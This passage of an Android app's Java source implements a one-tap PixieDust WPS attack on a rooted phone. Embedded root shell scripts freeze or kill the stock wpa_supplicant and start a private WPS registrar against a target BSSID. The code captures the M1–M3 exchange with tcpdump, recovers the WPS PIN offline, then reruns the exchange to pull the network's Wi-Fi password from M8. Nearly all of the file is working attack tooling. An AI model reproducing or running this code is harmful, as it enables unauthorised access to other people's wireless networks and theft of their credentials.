package ma.pixiedust.app.core;

import java.io.File;
import java.io.RandomAccessFile;
import java.nio.ByteBuffer;
import java.nio.charset.CharacterCodingException;
import java.nio.charset.CodingErrorAction;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * OneShot: PixieDust on the phone's own radio, under root, in one tap.
 *
 * <p>Ported from kimocoder's {@code oneshot.py} flow. The internal chip cannot
 * enter monitor mode, but Android's {@code wpa_supplicant} can act as a WPS
 * registrar, which is all OneShot actually needs:
 *
 * <ol>
 *   <li>a private supplicant is started with {@code -dd -K} and
 *       {@code WPS_REG <bssid> <reserve pin>} makes the AP (the enrollee) send
 *       M1 and M3;</li>
 *   <li>one {@code tcpdump} keeps the full M1-M3 exchange (the debug log is
 *       logcat on Android and clips the 192-byte DH keys; the pcap does not)
 *       while the {@code -K} log carries the 32-byte AuthKey;</li>
 *   <li>wifit3 solves the PIN offline, exactly like a monitor-mode capture;</li>
 *   <li>the exchange is repeated once with the real PIN and the Network Key is
 *       read from M8, with {@code save_config} as a fallback.</li>
 * </ol>
 *
 * <p>The framework supplicant is stopped and the same binary is run under su
 * with a private config for the duration of each exchange, then the service is
 * started again before the method returns. Nothing needs an OTG adapter.
 */
public final class OneShot {

    public interface Log {
        void line(String text);
    }

    /** What the capture half leaves behind for the offline engine. */
    public static final class CaptureRun {
        public boolean ok;
        public String pcap = "";
        public String log = "";
        public String error = "";
        public String detail = "";
        public int pcapBytes;
        public int authKeyLines;
        public int m1Lines;
        public int m3Lines;
    }

    /** What the live half read back from the supplicant. */
    public static final class VerifyRun {
        public boolean ok;
        public String psk = "";
        public String detail = "";
        public String status = "timeout";
        public String error = "";
        public String log = "";
    }

    private static final String BASE = "/data/local/tmp/pixiedust";
    /** A checksum-valid PIN the AP will reject, so M1/M3 come back with E-Hashes. */
    private static final String DUMMY_PIN = "12345670";

    /**
     * Control-socket folders used by stock supplicants. Android 5-9 use
     * /data/misc, Android 10+ moved to /data/vendor, and a few vendor ROMs keep
     * the older nested layout.
     */
    static final String SOCKET_DIRS =
            "/data/misc/wifi/sockets"
                    + " /data/vendor/wifi/sockets"
                    + " /data/vendor/wifi/wpa/sockets"
                    + " /data/misc/wifi/wpa_supplicant/sockets"
                    + " /data/vendor/wifi/wpa_supplicant/sockets"
                    + " /data/vendor/wpa/sockets";

    private OneShot() {
    }

    /**
     * A fresh log file for one exchange. A fixed name would make the transcript
     * replay the previous run's lines before the root script could remove it.
     */
    private static String logPath(String dir) {
        return dir + "/os-" + Long.toHexString(System.currentTimeMillis()) + ".log";
    }

    /**
     * The app's own storage, because SELinux denies an unprivileged app read
     * access to /data/local/tmp on Android 9+: root can write there, but the
     * transcript and the offline engine could never read the result back.
     */
    private static String artifactDir(String requested) {
        String dir = requested == null ? "" : requested.trim();
        return dir.isEmpty() ? BASE : dir;
    }

    /**
     * Runs one registrar exchange with the reserve PIN and keeps the exchange.
     * Returns the pcap/log paths only when the log actually carries an AuthKey
     * and the pcap actually carries packets. Nothing is left running.
     */
    public static CaptureRun capture(String bssid, int timeoutSeconds, Log log, String libDir,
                                     String workDir) {
        CaptureRun out = new CaptureRun();
        if (!hasRoot()) {
            out.error = "root_unavailable";
            return out;
        }
        String clean = safeBssid(bssid);
        if (clean.isEmpty()) {
            out.error = "bad_bssid";
            return out;
        }
        int wait = Math.max(8, Math.min(60, timeoutSeconds));
        String dir = artifactDir(workDir);
        String logFile = logPath(dir);
        String stepFile = logFile + ".step";
        String pcapFile = dir + "/os-" + Long.toHexString(System.currentTimeMillis()) + ".pcap";
        log.line("[INFO] Running wpa_supplicant…");
        Transcript transcript = new Transcript(logFile, stepFile, log, false);
        transcript.start();
        Root.Result run = Root.execMaster(
                "mkdir -p " + BASE + "\n"
                        + "cat > " + BASE + "/run.sh <<'PIXIE_EOF'\n"
                        + captureScript(clean, wait, logFile, stepFile, libDir, pcapFile)
                        + "\nPIXIE_EOF\n"
                        + "chmod 755 " + BASE + "/run.sh\n"
                        + "sh " + BASE + "/run.sh > " + BASE + "/result.txt 2>&1\n"
                        + "cat " + BASE + "/result.txt",
                (wait + 110) * 1000);
        transcript.stop();

        String text = run.output == null ? "" : run.output;
        out.pcap = value(text, "PCAP");
        out.log = value(text, "LOG");
        out.detail = text;
        out.pcapBytes = number(value(text, "PCAP_BYTES"));
        if (out.pcapBytes <= 0 && !out.pcap.isEmpty()) {
            // The script no longer measures the file: wc is absent from
            // Android 5.1, and app storage lets Java stat its own artifact.
            out.pcapBytes = (int) Math.min(Integer.MAX_VALUE, new File(out.pcap).length());
        }
        out.authKeyLines = number(value(text, "AUTHKEY_LINES"));
        out.m1Lines = number(value(text, "M1_LINES"));
        out.m3Lines = number(value(text, "M3_LINES"));

        boolean done = finished(text);
        if (out.pcap.isEmpty() || out.log.isEmpty()) {
            out.error = firstProblem(text);
            if (out.error.isEmpty()) {
                out.error = "the capture produced no file";
            }
            return out;
        }
        if (!done || out.pcapBytes <= 24 || out.authKeyLines <= 0) {
            out.error = firstProblem(text);
            if (out.error.isEmpty()) {
                out.error = out.authKeyLines <= 0
                        ? "the AP did not start WPS (maybe locked)"
                        : "the packet capture is empty";
            }
            return out;
        }
        out.ok = true;
        return out;
    }

    /**
     * Second registrar exchange with the recovered PIN. Reads the Network Key
     * from M8 and falls back to the supplicant's saved config.
     */
    public static VerifyRun verify(String bssid, String pin, int timeoutSeconds, Log log,
                                   String libDir, String workDir) {
        VerifyRun out = new VerifyRun();
        if (!hasRoot()) {
            out.error = "root_unavailable";
            return out;
        }
        String clean = safeBssid(bssid);
        if (clean.isEmpty() || pin == null || !pin.matches("\\d{8}")) {
            out.error = "bad_arguments";
            return out;
        }
        int wait = Math.max(8, Math.min(60, timeoutSeconds));
        String logFile = logPath(artifactDir(workDir));
        String stepFile = logFile + ".step";
        log.line("[INFO] Trying PIN '" + pin + "'…");
        Transcript transcript = new Transcript(logFile, stepFile, log, true);
        transcript.start();
        Root.Result run = Root.execMaster(
                "mkdir -p " + BASE + "\n"
                        + "cat > " + BASE + "/run.sh <<'PIXIE_EOF'\n"
                        + verifyScript(clean, pin, wait, logFile, stepFile, libDir)
                        + "\nPIXIE_EOF\n"
                        + "chmod 755 " + BASE + "/run.sh\n"
                        + "sh " + BASE + "/run.sh > " + BASE + "/result.txt 2>&1\n"
                        + "cat " + BASE + "/result.txt",
                (wait + 120) * 1000);
        transcript.stop();
        out.log = logFile;

        String text = run.output == null ? "" : run.output;
        out.detail = text;
        out.status = value(text, "STATUS");
        if (out.status.isEmpty()) {
            out.status = "timeout";
        }

        String psk = networkKeyAscii(value(text, "NETKEY_LEN"), value(text, "NETKEY"));
        if (psk.isEmpty()) {
            psk = value(text, "PSK");
        }
        if (!psk.isEmpty()) {
            out.ok = true;
            out.psk = psk;
            return out;
        }
        out.error = firstProblem(text);
        if (out.error.isEmpty()) {
            // The script classifies a failed exchange: a NACK means this PIN is
            // wrong, while a finished exchange without a key is a local parse
            // problem.  Both used to collapse into "no_psk".
            if (text.contains("VERDICT=locked")) {
                out.error = "the access point locked WPS after the recover attempt";
            } else if (text.contains("VERDICT=rejected")) {
                out.error = "the access point rejected the PIN";
            } else if (text.contains("VERDICT=no_key")) {
                out.error = "the WPS exchange finished without a Network Key";
            } else if (text.contains("VERDICT=no_response")) {
                out.error = "the access point did not answer the WPS request";
            } else {
                out.error = "no_psk";
            }
        }
        return out;
    }

    /**
     * Puts the phone's own supplicant back in charge after a run that kept the
     * private one alive. Cheap when the stock service is already running.
     */
    public static void restore() {
        Root.execMaster("BASE=" + BASE + "\n"
                + pidFunction()
                + ifaceFunction()
                + "pickif\n"
                + "STOCK=\"\"\n"
                + "for d in " + SOCKET_DIRS + "; do\n"
                + "  if [ -S \"$d/$IF\" ]; then STOCK=$d; break; fi\n"
                + "done\n"
                + "[ -n \"$STOCK\" ] || STOCK=/data/misc/wifi/sockets\n"
                // The attack may have frozen the stock supplicant instead of
                // killing it. Resume it first; when that happened, force the
                // full restart below so the phone does not stay on the AP the
                // registrar connected to.
                + "FROZEN=\"\"\n"
                + "if [ -s \"$BASE/frozen\" ]; then\n"
                + "  FROZEN=1\n"
                + "  for p in $(cat \"$BASE/frozen\"); do kill -CONT \"$p\" 2>/dev/null; done\n"
                + "  rm -f \"$BASE/frozen\"\n"
                + "fi\n"
                + "p=$(cat \"$BASE/spid\" 2>/dev/null)\n"
                // The private supplicant can run the vendor binary at its own
                // path, so match the private config too, not just the copy.
                + "if [ -n \"$p\" ] && [ -d \"/proc/$p\" ]; then\n"
                // grep reads the NUL-separated cmdline as binary text; that
                // needs no tr, which Android 5.1's toolbox does not ship.
                + "  if grep -aq -e 'pixiedust/wpa.conf' \"/proc/$p/cmdline\" 2>/dev/null"
                + " || grep -aq -e 'pixiedust/wpa_bin' \"/proc/$p/cmdline\" 2>/dev/null; then\n"
                + "    kill \"$p\" 2>/dev/null\n"
                + "  fi\n"
                + "  i=0\n"
                + "  while kill -0 \"$p\" 2>/dev/null && [ $i -lt 10 ]; do i=$((i+1)); sleep 0.1; done\n"
                + "  kill -9 \"$p\" 2>/dev/null\n"
                + "fi\n"
                + "m=$(cat \"$BASE/mount\" 2>/dev/null)\n"
                + "[ -n \"$m\" ] && umount \"$m\" 2>/dev/null\n"
                + "rm -f \"$BASE/spid\" \"$BASE/mount\" \"$BASE/handoff\"\n"
                + "umount /system/bin/wpa_supplicant 2>/dev/null\n"
                + "umount /vendor/bin/hw/wpa_supplicant 2>/dev/null\n"
                + "s1=$(getprop init.svc.p2p_supplicant 2>/dev/null)\n"
                + "s2=$(getprop init.svc.wpa_supplicant 2>/dev/null)\n"
                // The init state, not a leftover socket file, says whether the
                // stock supplicant is really up: a killed process leaves its
                // socket behind.
                + "RUN=0\n"
                + "case \"$s1\" in running) RUN=1 ;; esac\n"
                + "case \"$s2\" in running) RUN=1 ;; esac\n"
                // A running init state alone is not health: after a handover
                // the service can be "running" while wlan0 or its socket is
                // gone. Only then is a full stop/start and a Wi-Fi toggle
                // worth the extra seconds.
                + "if [ -z \"$FROZEN\" ] && [ \"$RUN\" = \"1\" ] && [ -e \"/sys/class/net/$IF\" ] && [ -S \"$STOCK/$IF\" ]; then exit 0; fi\n"
                + "SVC=\"\"\n"
                + "case \"$s1\" in running|restarting) SVC=p2p_supplicant ;; esac\n"
                + "if [ -z \"$SVC\" ]; then case \"$s2\" in running|restarting) SVC=wpa_supplicant ;; esac; fi\n"
                + "if [ -z \"$SVC\" ] && [ -n \"$s1\" ]; then SVC=p2p_supplicant; fi\n"
                + "if [ -z \"$SVC\" ] && [ -n \"$s2\" ]; then SVC=wpa_supplicant; fi\n"
                + "[ -n \"$SVC\" ] || SVC=p2p_supplicant\n"
                + "q=$(spids)\n"
                + "for p in $q; do kill -CONT \"$p\" 2>/dev/null; done\n"
                + "stop \"$SVC\" 2>/dev/null\n"
                + "i=0\n"
                + "q=$(spids)\n"
                + "while [ -n \"$q\" ] && [ $i -lt 10 ]; do i=$((i+1)); sleep 0.1; q=$(spids); done\n"
                + "start \"$SVC\" 2>/dev/null\n"
                + "i=0\n"
                + "while [ $i -lt 60 ]; do i=$((i+1)); [ -S \"$STOCK/$IF\" ] && [ -e \"/sys/class/net/$IF\" ] && break; sleep 0.25; done\n"
                + "if [ ! -e \"/sys/class/net/$IF\" ] || [ ! -S \"$STOCK/$IF\" ]; then\n"
                + "  svc wifi disable 2>/dev/null\n"
                + "  sleep 2\n"
                + "  svc wifi enable 2>/dev/null\n"
                + "  i=0\n"
                + "  while [ $i -lt 60 ]; do i=$((i+1)); [ -S \"$STOCK/$IF\" ] && [ -e \"/sys/class/net/$IF\" ] && break; sleep 0.25; done\n"
                + "fi\n", 45000);
    }

    // ---------------------------------------------------------------- transcript

    /**
     * Follows the supplicant debug log the way OneShot reads its own pipe, and
     * prints the lines a terminal would show: {@code [*]} steps, {@code [+]}
     * results, {@code [P]} keys and {@code [-]} errors. Android sends the
     * supplicant debug output to logcat, so the script writes that log to a
     * file and this thread tails it while the exchange runs.
     */
    private static final class Transcript implements Runnable {
        private final String path;
        /** Shell-written progress lines, visible before the WPS log exists. */
        private final String stepPath;
        private final Log log;
        private final Thread thread;
        private volatile boolean running = true;
        private long offset;
        private long stepOffset;
        private String partial = "";
        private String stepPartial = "";
        private String lastLine = "";
        /** The verify pass repeats the association the capture already printed. */
        private final boolean quietHandshake;

        Transcript(String path, String stepPath, Log log, boolean quietHandshake) {
            this.path = path;
            this.stepPath = stepPath == null ? "" : stepPath;
            this.log = log;
            this.quietHandshake = quietHandshake;
            this.thread = new Thread(this, "oneshot-log");
            this.thread.setDaemon(true);
        }

        void start() {
            thread.start();
        }

        void stop() {
            running = false;
            try {
                thread.join(1500L);
            } catch (InterruptedException interrupted) {
                Thread.currentThread().interrupt();
            }
            drain();
        }

        @Override
        public void run() {
            while (running) {
                drain();
                try {
                    Thread.sleep(300L);
                } catch (InterruptedException interrupted) {
                    Thread.currentThread().interrupt();
                    return;
                }
            }
        }

        private void drain() {
            drainFile(path, false);
            drainFile(stepPath, true);
        }

        /** Tails one file; a step file carries ready-to-print terminal lines. */
        private void drainFile(String filePath, boolean steps) {
            if (filePath == null || filePath.isEmpty()) {
                return;
            }
            File file = new File(filePath);
            if (!file.exists()) {
                return;
            }
            long start = steps ? stepOffset : offset;
            String tail = steps ? stepPartial : partial;
            try (RandomAccessFile raf = new RandomAccessFile(file, "r")) {
                long length = raf.length();
                boolean reset = length < start;
                if (reset) {
                    start = 0;
                    tail = "";
                }
                if (length <= start) {
                    if (reset) {
                        save(steps, 0, "");
                    }
                    return;
                }
                raf.seek(start);
                byte[] buffer = new byte[(int) Math.min(64 * 1024, length - start)];
                int read = raf.read(buffer);
                if (read <= 0) {
                    return;
                }
                start += read;
                tail += new String(buffer, 0, read, StandardCharsets.UTF_8);
                int cut;
                while ((cut = tail.indexOf('\n')) >= 0) {
                    String line = tail.substring(0, cut);
                    tail = tail.substring(cut + 1);
                    if (steps) {
                        if (!line.trim().isEmpty()) {
                            emit(line.trim());
                        }
                        continue;
                    }
                    for (String text : formatLogLine(line)) {
                        emit(text);
                    }
                }
                save(steps, start, tail);
            } catch (Throwable ignored) {
                // The script may be recreating the file; the next tick retries.
            }
        }

        private void save(boolean steps, long start, String tail) {
            if (steps) {
                stepOffset = start;
                stepPartial = tail;
            } else {
                offset = start;
                partial = tail;
            }
        }

        private void emit(String text) {
            if (quietHandshake && isHandshakeNoise(text)) {
                return;
            }
            if (text.equals(lastLine)) {
                // Retries repeat whole blocks; a terminal only shows a step
                // once while it is still the current one.
                return;
            }
            lastLine = text;
            log.line(text);
        }
    }

    private static final Pattern MAC_ADDRESS = Pattern.compile(
            "(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}");

    /** One supplicant log line turned into OneShot terminal lines. */
    private static List<String> formatLogLine(String raw) {
        if (raw == null || raw.isEmpty()) {
            return Collections.emptyList();
        }
        if (raw.contains("Received WSC_NACK")) {
            List<String> lines = new ArrayList<>(2);
            lines.add("[INFO] Received WSC NACK");
            lines.add("[ERROR] Error: wrong PIN code");
            return lines;
        }
        if (raw.contains("WPS-FAIL")) {
            // Not part of the OneShot transcript; the NACK line already told
            // the story, so keep the terminal clean.
            return Collections.emptyList();
        }
        if (raw.contains("Building Message M")) {
            String n = digitsAfter(raw, "Building Message M");
            return n.isEmpty() ? Collections.emptyList()
                    : Collections.singletonList("[INFO] Sending WPS Message M" + n + "…");
        }
        if (raw.contains("Received M")) {
            String n = digitsAfter(raw, "Received M");
            if (n.isEmpty()) {
                return Collections.emptyList();
            }
            List<String> lines = new ArrayList<>(2);
            lines.add("[INFO] Received WPS Message M" + n);
            if ("5".equals(n)) {
                lines.add("[OK] The first half of the PIN is valid");
            }
            return lines;
        }
        if (raw.contains("Network Key - hexdump")) {
            // OneShot never prints the raw M8 hexdump: the password is announced by
            // the credential block once the exchange has finished.
            return Collections.emptyList();
        }
        if (raw.contains("Authentication response")) {
            return Collections.singletonList("[INFO] Authenticated");
        }
        if (raw.contains("Trying to authenticate with")) {
            return Collections.singletonList("[INFO] Authenticating…");
        }
        if (raw.contains("Trying to associate with")) {
            return Collections.singletonList("[INFO] Associating with AP…");
        }
        if (raw.contains("Associated with")) {
            // Both the driver and the interface line report the same event; the
            // terminal showed it twice, OneShot shows it once.
            if (raw.contains("nl80211:")) {
                return Collections.emptyList();
            }
            String mac = lastMac(raw);
            return mac.isEmpty() ? Collections.emptyList()
                    : Collections.singletonList("[OK] Associated with " + mac);
        }
        if (raw.contains("EAPOL: txStart")) {
            return Collections.singletonList("[INFO] Sending EAPOL Start…");
        }
        if (raw.contains("EAP entering state IDENTITY")) {
            return Collections.singletonList("[INFO] Received Identity Request");
        }
        if (raw.contains("using real identity")) {
            return Collections.singletonList("[INFO] Sending Identity Response…");
        }
        if (raw.contains("-> SCANNING")) {
            return Collections.singletonList("[INFO] Scanning…");
        }
        return Collections.emptyList();
    }

    private static boolean isHandshakeNoise(String text) {
        return text.startsWith("[OK] Associated with ")
                || text.equals("[INFO] Associating with AP…")
                || text.equals("[INFO] Authenticated")
                || text.equals("[INFO] Authenticating…");
    }

    /** Digits that follow {@code key}, or "" when the line is something else. */
    private static String digitsAfter(String raw, String key) {
        int at = raw.indexOf(key);
        if (at < 0) {
            return "";
        }
        int i = at + key.length();
        int start = i;
        while (i < raw.length() && Character.isDigit(raw.charAt(i)) && i - start < 2) {
            i++;
        }
        if (i == start) {
            return "";
        }
        int end = i;
        // WPS 2.0 logs "Building Message M2D"; OneShot drops the D and shows M2.
        if (i < raw.length() && raw.charAt(i) == 'D') {
            i++;
        }
        if (i < raw.length() && Character.isLetterOrDigit(raw.charAt(i))) {
            return "";
        }
        return raw.substring(start, end);
    }

    private static String lastMac(String raw) {
        Matcher matcher = MAC_ADDRESS.matcher(raw);
        String found = "";
        while (matcher.find()) {
            found = matcher.group();
        }
        return found.toUpperCase(Locale.US);
    }

    // ------------------------------------------------------------- shell scripts

    /**
     * POSIX sh: every {@code wpa_supplicant} PID. {@code pidof} is missing from
     * the Android 5 toolbox and from a few vendor shells, and a {@code ps} grep
     * would match this very script's command line, so fall back to
     * {@code /proc/<pid>/comm}, which exists everywhere.
     */
    private static String pidFunction() {
        return ""
                // pidof is absent from Android 5.1's toolbox, but when it is
                // there an empty answer is final. Scanning every /proc entry
                // forks a cat per process; on a modern phone that turned the
                // handover into a 20-second stall and the framework removed
                // wlan0 before the private supplicant could open it.
                + "spids() {\n"
                + "  if command -v pidof >/dev/null 2>&1; then\n"
                + "    pidof wpa_supplicant 2>/dev/null\n"
                + "    return\n"
                + "  fi\n"
                + "  for d in /proc/[0-9]*; do\n"
                + "    [ \"$(cat \"$d/comm\" 2>/dev/null)\" = \"wpa_supplicant\" ] && echo \"${d##*/}\"\n"
                + "  done\n"
                + "}\n";
    }

    /**
     * POSIX sh: sets IF to the station interface. The framework property is
     * empty on several vendor ROMs, and hard-coding wlan0 then makes every
     * later step fail on a device that names its radio differently.
     */
    private static String ifaceFunction() {
        return ""
                + "pickif() {\n"
                + "  IF=$(getprop wifi.interface 2>/dev/null)\n"
                + "  [ -n \"$IF\" ] || IF=$(getprop ro.wifi.interface 2>/dev/null)\n"
                + "  if [ -z \"$IF\" ] || [ ! -d \"/sys/class/net/$IF\" ]; then\n"
                + "    IF=\"\"\n"
                + "    for d in /sys/class/net/*; do\n"
                + "      n=${d##*/}\n"
                + "      case \"$n\" in wlan*|wifi*) IF=$n; break;; esac\n"
                + "    done\n"
                + "    [ -n \"$IF\" ] || IF=wlan0\n"
                + "  fi\n"
                + "}\n";
    }

    /**
     * @param keep leave the private supplicant running when the script reaches
     *             DONE, so the verify pass does not have to start it again.
     */
    private static String commonPreamble(int guardSeconds, String libDir, boolean keep,
                                         String stepFile) {
        boolean direct = android.os.Build.VERSION.SDK_INT <= 22;
        // The bind-mounted wrapper only makes sense on Android 6-9, where the
        // supplicant still lives in /system and its copy links against the
        // default namespace. Android 10 moved it to /vendor, so the original
        // path is the only one the linker can load.
        boolean wrap = !direct && android.os.Build.VERSION.SDK_INT <= 28;
        String lib = shellQuote(libDir);
        return ""
                + "BASE=" + BASE + "\n"
                + "LIB=" + lib + "\n"
                + "STEPS=" + shellQuote(stepFile) + "\n"
                + "T0=$(date +%s)\n"
                + "mark() { echo \"$1 $(date +%s)\" >> \"$BASE/timing.txt\"; }\n"
                // The app tails this file while the start phase runs; without it
                // the terminal shows one line for a minute on slow phones.
                + "step() { echo \"$1\" >> \"$STEPS\" 2>/dev/null; chmod 644 \"$STEPS\" 2>/dev/null; }\n"
                + pidFunction()
                + ifaceFunction()
                + "pickif\n"
                + "BIN=$BASE/wpa_bin\n"
                + "WRAP=$BASE/wpa_wrap\n"
                + "CONF=$BASE/wpa.conf\n"
                + "SRC=\"\"\n"
                + "REAL=\"\"\n"
                + "SVC=\"\"\n"
                + "STOPPED=\"\"\n"
                + "STOCK=\"\"\n"
                + "SOCK=\"\"\n"
                + "DRIVER=nl80211\n"
                + "GLOBAL=@android:wpa_wlan0\n"
                // Android 10 moved the supplicant and its control sockets from
                // /system and /data/misc to /vendor and /data/vendor, so detect
                // the layout instead of assuming the Android 5-9 one.
                + "detect() {\n"
                // The running supplicant knows its own socket folder and binary;
                // ask it first, then fall back to the well-known layouts.
                + "  set -- $(spids)\n"
                + "  WPID=\"\"\n"
                + "  [ $# -gt 0 ] && WPID=$1\n"
                + "  if [ -n \"$WPID\" ]; then\n"
                + "    REAL=$(readlink \"/proc/$WPID/exe\" 2>/dev/null)\n"
                // The cmdline is NUL-separated. grep reads it as binary text
                // and prints the option with its attached value, so no
                // tr/sed/head (absent from Android 5.1's toolbox) is needed.
                + "    set -- $(grep -ao -e '-c[^[:cntrl:]]*' \"/proc/$WPID/cmdline\" 2>/dev/null)\n"
                + "    CFG=${1#-c}\n"
                + "    set -- $(grep -ao -e '-i[^[:cntrl:]]*' \"/proc/$WPID/cmdline\" 2>/dev/null)\n"
                + "    d=${1#-i}\n"
                + "    [ -n \"$d\" ] && IF=$d\n"
                + "    set -- $(grep -ao -e '-g[^[:cntrl:]]*' \"/proc/$WPID/cmdline\" 2>/dev/null)\n"
                + "    g=${1#-g}\n"
                + "    [ -n \"$g\" ] && GLOBAL=$g\n"
                // Our own private config starts a registrar whose ctrl_interface
                // is $STOCK/pixie, not the stock folder; using it as STOCK would
                // nest one pixie folder deeper on every reuse.
                + "    case \"$CFG\" in *pixiedust*) CFG=\"\" ;; esac\n"
                + "    if [ -n \"$CFG\" ] && [ -r \"$CFG\" ]; then\n"
                + "      d=$(grep -a -m1 -e '^ctrl_interface=' \"$CFG\" 2>/dev/null)\n"
                + "      d=${d#ctrl_interface=}\n"
                + "      d=${d#DIR=}\n"
                + "      d=${d%% *}\n"
                + "      [ -n \"$d\" ] && [ -d \"$d\" ] && STOCK=$d\n"
                + "    fi\n"
                // Newer builds move the socket path to -O instead of the
                // config; when it names a real directory it wins.
                + "    set -- $(grep -ao -e '-O[^[:cntrl:]]*' \"/proc/$WPID/cmdline\" 2>/dev/null)\n"
                + "    d=${1#-O}\n"
                + "    d=${d#DIR=}\n"
                + "    d=${d%% *}\n"
                + "    [ -n \"$d\" ] && [ -d \"$d\" ] && STOCK=$d\n"
                + "  fi\n"
                // The verify pass may run after the framework killed the private
                // supplicant, so no process is left to inspect. Keep the folder
                // the capture used; guessing the first existing directory picks
                // /data/misc on Android 10+, where the vendor sup cannot write.
                + "  if [ -z \"$STOCK\" ] && [ -r \"$BASE/stock\" ]; then\n"
                + "    d=$(cat \"$BASE/stock\" 2>/dev/null)\n"
                + "    [ -n \"$d\" ] && [ -d \"$d\" ] && STOCK=$d\n"
                + "  fi\n"
                + "  if [ -z \"$STOCK\" ]; then\n"
                + "    for d in " + SOCKET_DIRS + " \"$BASE/sock\"; do\n"
                + "      if [ -S \"$d/$IF\" ]; then STOCK=$d; break; fi\n"
                + "    done\n"
                + "  fi\n"
                + "  if [ -z \"$STOCK\" ]; then\n"
                + "    for d in " + SOCKET_DIRS + "; do\n"
                + "      if [ -d \"$d\" ]; then STOCK=$d; break; fi\n"
                + "    done\n"
                + "  fi\n"
                // Android 10 moved the control socket to /data/vendor. If the
                // old /data/misc folder still exists but carries no interface
                // socket, it is the wrong guess for this device.
                + "  SDK=$(getprop ro.build.version.sdk 2>/dev/null)\n"
                + "  if [ -n \"$SDK\" ] && [ \"$SDK\" -ge 29 ] 2>/dev/null && [ ! -S \"$STOCK/$IF\" ]; then\n"
                + "    for d in /data/vendor/wifi/wpa/sockets /data/vendor/wifi/sockets /data/vendor/wpa/sockets; do\n"
                + "      if [ -d \"$d\" ]; then STOCK=$d; break; fi\n"
                + "    done\n"
                + "  fi\n"
                + "  [ -n \"$STOCK\" ] || STOCK=$BASE/sock\n"
                + "  echo \"$STOCK\" > \"$BASE/stock\" 2>/dev/null\n"
                + "  SOCK=$STOCK/pixie\n"
                + "  for b in \"$REAL\" /system/bin/wpa_supplicant /vendor/bin/wpa_supplicant /vendor/bin/hw/wpa_supplicant /system/xbin/wpa_supplicant /apex/com.android.wifi/bin/wpa_supplicant; do\n"
                + "    if [ -n \"$b\" ] && [ -x \"$b\" ]; then SRC=$b; break; fi\n"
                + "  done\n"
                + "  if [ -z \"$SRC\" ]; then SRC=$(command -v wpa_supplicant 2>/dev/null); fi\n"
                + "  case \"$SRC\" in /*) ;; *) SRC=\"\" ;; esac\n"
                + "  s1=$(getprop init.svc.p2p_supplicant 2>/dev/null)\n"
                + "  s2=$(getprop init.svc.wpa_supplicant 2>/dev/null)\n"
                + "  case \"$s1\" in running|restarting) SVC=p2p_supplicant ;; esac\n"
                + "  if [ -z \"$SVC\" ]; then case \"$s2\" in running|restarting) SVC=wpa_supplicant ;; esac; fi\n"
                + "  if [ -z \"$SVC\" ]; then if [ -n \"$s1\" ]; then SVC=p2p_supplicant; else SVC=wpa_supplicant; fi; fi\n"
                + "  echo \"ENV IF=$IF STOCK=$STOCK SRC=$SRC SVC=$SVC\"\n"
                + "}\n"
                + "upif() { ifconfig \"$IF\" up 2>/dev/null || ip link set \"$IF\" up 2>/dev/null; }\n"
                // wpa_supplicant refuses WPS while the framework has the
                // interface disabled: it only logs "Skip scan - interface
                // disabled" and the exchange never starts, so no M1 and no
                // Network Key ever arrive.  WifiService removes and re-adds
                // wlan0 a few seconds after its supplicant is frozen, so wait
                // for the driver's enabled event before sending anything.
                + "waitenabled() {\n"
                + "  T0W=$(date +%s)\n"
                + "  while [ $(( $(date +%s) - T0W )) -lt 12 ]; do\n"
                + "    if [ -e \"/sys/class/net/$IF\" ]; then\n"
                + "      ST=\"\"\n"
                + "      for l in $(PIXIE_WPA_TIMEOUT_MS=1200 \"$WCLI\" -p \"$SOCK\" -i \"$IF\" status 2>/dev/null); do\n"
                + "        case \"$l\" in wpa_state=*) ST=${l#wpa_state=} ;; esac\n"
                + "      done\n"
                + "      case \"$ST\" in\n"
                + "        \"\"|INTERFACE_DISABLED) upif ;;\n"
                + "        *) return 0 ;;\n"
                + "      esac\n"
                + "    else\n"
                + "      upif\n"
                + "    fi\n"
                + "    sleep 0.25\n"
                + "  done\n"
                + "  return 1\n"
                + "}\n"
                // Ask the AP to start WPS, then prove that the request really
                // reached it.  When the interface was disabled at that instant
                // hostap prints "Skip scan - interface disabled" and never
                // sends M1, so the command is repeated once the interface is
                // back (two tries cover a framework re-add).
                + "wpsreg() {\n"
                + "  B4=$1\n"
                + "  P=$2\n"
                + "  L=$3\n"
                + "  n=0\n"
                + "  while [ $n -lt 3 ]; do\n"
                + "    n=$((n+1))\n"
                + "    waitenabled\n"
                + "    BM=$(grep -a -c 'Received M1' \"$L\" 2>/dev/null)\n"
                + "    BS=$(grep -a -c 'Skip scan - interface disabled' \"$L\" 2>/dev/null)\n"
                + "    : > \"$BASE/reg.txt\"\n"
                + "    \"$WCLI\" -p \"$SOCK\" -i \"$IF\" wps_reg \"$B4\" \"$P\" > \"$BASE/reg.txt\" 2>&1\n"
                + "    REG=$(cat \"$BASE/reg.txt\" 2>/dev/null)\n"
                + "    case \"$REG\" in\n"
                + "      *[Uu][Nn][Kk][Nn][Oo][Ww][Nn]*) return 17 ;;\n"
                + "      *[Oo][Kk]*) ;;\n"
                // FAIL / FAIL-BUSY: the capture's exchange can still be closing
                // inside the supplicant when the verify pass fires. The old code
                // gave up on the spot, which looked like a locked or refused AP.
                + "      *) [ $n -lt 3 ] && { sleep 0.7; upif; continue; } ; return 17 ;;\n"
                + "    esac\n"
                + "    j=0\n"
                + "    SKIPPED=\"\"\n"
                + "    while [ $j -lt 8 ]; do\n"
                + "      sleep 0.25\n"
                + "      j=$((j+1))\n"
                + "      AM=$(grep -a -c 'Received M1' \"$L\" 2>/dev/null)\n"
                + "      [ -n \"$AM\" ] && [ \"$AM\" != \"$BM\" ] && return 0\n"
                + "      AC=$(grep -a -c 'Skip scan - interface disabled' \"$L\" 2>/dev/null)\n"
                + "      if [ -n \"$AC\" ] && [ \"$AC\" != \"$BS\" ]; then SKIPPED=1; break; fi\n"
                + "    done\n"
                + "    [ -n \"$SKIPPED\" ] || return 0\n"
                + "  done\n"
                + "  return 0\n"
                + "}\n"
                // Run the real binary at its own path, so the linker resolves the
                // same vendor/system libraries init would.
                + "launch() {\n"
                + "  rm -f \"$SOCK/$IF\" 2>/dev/null\n"
                + "  upif\n"
                // OneShot passes one comma-separated driver list. Android's
                // vendor binary rejects unknown names in that list (hostapd,
                // wired) and exits without a word, so the backend is chosen by
                // the caller and retried instead.
